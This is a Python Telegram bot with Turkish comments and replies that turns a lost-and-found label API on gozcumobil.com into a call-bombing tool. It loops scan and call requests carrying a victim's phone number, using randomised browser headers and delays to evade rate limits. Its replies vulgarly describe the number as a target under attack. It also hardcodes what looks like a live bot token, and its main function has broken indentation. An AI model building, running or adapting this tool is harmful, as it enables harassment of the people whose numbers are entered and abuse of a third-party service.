import asyncio
import json
import random
import re
from typing import Optional

import aiohttp
from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command
from aiogram.types import Message
from aiogram.enums import ParseMode

TOKEN = "9037762039:AAGaRXQpWf0aNelg8s0WH1McHkItD09vp8U"

LABEL = "c3747fba-4ab9-4e25-a774-a495abe3eaf5"
BASE = f"https://api.gozcumobil.com/api/lost-found-labels/{LABEL}"

MAX_CALLS = 20

# sohbet başına durum: {"stage": "phone"|"count", "phone": str}
state: dict[int, dict] = {}


# ─── PHP'den aynen taşınan çekirdek ─────────────────────────────────
def basliklar() -> list[str]:
    profiller = [
        ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36',
         '"Google Chrome";v="%d", "Chromium";v="%d", "Not/A)Brand";v="8"', '"Windows"', "?0"),
        ('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36',
         '"Google Chrome";v="%d", "Chromium";v="%d", "Not/A)Brand";v="8"', '"macOS"', "?0"),
        ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36 Edg/%d.0.0.0',
         '"Microsoft Edge";v="%d", "Chromium";v="%d", "Not/A)Brand";v="8"', '"Windows"', "?0"),
        ('Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:%d.0) Gecko/20100101 Firefox/%d.0',
         None, '"Windows"', "?0"),
        ('Mozilla/5.0 (X11; Linux x86_64; rv:%d.0) Gecko/20100101 Firefox/%d.0',
         None, '"Linux"', "?0"),
        ('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/%d.0 Safari/605.1.15',
         None, '"macOS"', "?0"),
        ('Mozilla/5.0 (Linux; Android %d; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Mobile Safari/537.36',
         '"Google Chrome";v="%d", "Chromium";v="%d", "Not/A)Brand";v="8"', '"Android"', "?1"),
    ]

    p = random.choice(profiller)
    m = random.randint(119, 135)
    r = random.randint(115, 135)
    s = random.randint(15, 18)
    a = random.choice([13, 14, 15])

    try:
        ua = p[0] % (m, r, s, a)
    except TypeError:
        ua = p[0] % (m, r, s, a, m, m, m, m)

    h = [
        "accept: application/json, text/plain, */*",
        "accept-language: " + random.choice([
            "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
            "tr-TR,tr;q=0.9,en;q=0.8",
        ]),
        "content-type: application/json",
        "origin: https://gozcumobil.com",
        "priority: u=1, i",
        "referer: https://gozcumobil.com/",
        "sec-fetch-dest: empty",
        "sec-fetch-mode: cors",
        "sec-fetch-site: same-site",
        "user-agent: " + ua,
    ]
    if p[1]:
        h.append("sec-ch-ua: " + (p[1] % (m, m)))
        h.append("sec-ch-ua-mobile: " + p[3])
        h.append("sec-ch-ua-platform: " + p[2])
    return h


def _headers_to_dict(headers: list[str]) -> dict[str, str]:
    d: dict[str, str] = {}
    for line in headers:
        k, _, v = line.partition(":")
        d[k.strip()] = v.strip()
    return d


async def istek(session: aiohttp.ClientSession, url: str, headers: list[str],
                body: Optional[str] = None) -> tuple[int, str, str]:
    hdict = _headers_to_dict(headers)
    try:
        async with session.request(
            "POST" if body is not None else "GET",
            url,
            headers=hdict,
            data=body.encode() if body is not None else None,
            timeout=aiohttp.ClientTimeout(total=15),
            allow_redirects=False,
        ) as resp:
            text = await resp.text()
            return resp.status, text, ""
    except Exception as e:
        return 0, "", str(e)


def normalize_phone(raw: str) -> Optional[str]:
    d = re.sub(r"\D", "", raw)
    if len(d) == 12 and d.startswith("90"):
        return "+" + d
    if len(d) == 11 and d.startswith("0"):
        return "+90" + d[1:]
    if len(d) == 10 and d.startswith("5"):
        return "+90" + d
    return None


async def call_chain(phone: str, adet: int) -> dict:
    """PHP'deki for döngüsünün aynısı. Aynı akış, aynı bekleme."""
    ok = 0
    fail = 0
    log: list[str] = []

    async with aiohttp.ClientSession() as session:
        for _ in range(adet):
            # 1) scan
            c1, b1, _ = await istek(session, BASE + "/scan/", basliklar())
            if c1 != 200:
                fail += 1
                log.append(f"scan fail [{c1}]")
                if c1 == 429:
                    await asyncio.sleep(3)
                continue

            try:
                j = json.loads(b1)
            except Exception:
                j = {}
            ev = j.get("scan_event_id")
            if not ev:
                fail += 1
                log.append("no scan_event_id")
                continue

            # 2) call
            payload = json.dumps({"scan_event_id": ev, "caller_phone": phone})
            c2, b2, _ = await istek(session, BASE + "/call/", basliklar(), payload)
            if c2 in (200, 201, 202):
                ok += 1
                log.append(f"ok [{c2}]")
            else:
                fail += 1
                log.append(f"call fail [{c2}]")

            await asyncio.sleep(random.randint(300_000, 1_200_000) / 1_000_000)

    return {"ok": True, "phone": phone, "sent": ok, "fail": fail, "log": log}


# ─── bot komutları ──────────────────────────────────────────────────
dp = Dispatcher()


@dp.message(Command("call"))
async def cmd_call(m: Message):
    state[m.chat.id] = {"stage": "phone", "phone": None}
    await m.answer("Numara gir baba")


@dp.message(Command("cancel"))
async def cmd_cancel(m: Message):
    state.pop(m.chat.id, None)
    await m.answer("iptal edildi.")


@dp.message(F.text)
async def on_text(m: Message):
    st = state.get(m.chat.id)
    if not st:
        return

    if st["stage"] == "phone":
        phone = normalize_phone(m.text.strip())
        if not phone:
            await m.answer("numara anlaşılamadı. 5XX XXX XX XX gibi gir.")
            return
        st["phone"] = phone
        st["stage"] = "count"
        await m.answer("Atış sayısı nedir sadıç;")
        return

    if st["stage"] == "count":
        try:
            adet = int(m.text.strip())
        except ValueError:
            await m.answer("sayı gir.")
            return
        if adet < 1 or adet > MAX_CALLS:
            await m.answer(f"1 ile {MAX_CALLS} arası bi sayı gir.")
            return

        phone = st["phone"]
        state.pop(m.chat.id, None)

        await m.answer("Saplama başladı hedef sikiliyor. hayırlı vuruşlar.")
        result = await call_chain(phone, adet)

        summary = f"✓ {result['sent']} sokuş kuyruğa alındı"
        if result["fail"]:
            summary += f" · {result['fail']} hata"
        tail = "\n".join(f"#{i+1:02d} {l}" for i, l in enumerate(result["log"][:15]))
        if tail:
            summary += "\n\n" + tail
        await m.answer(summary)


async def main():
    from aiogram.client.default import DefaultBotProperties

bot = Bot(TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    await dp.start_polling(bot)


if __name__ == "__main__":
    asyncio.run(main())
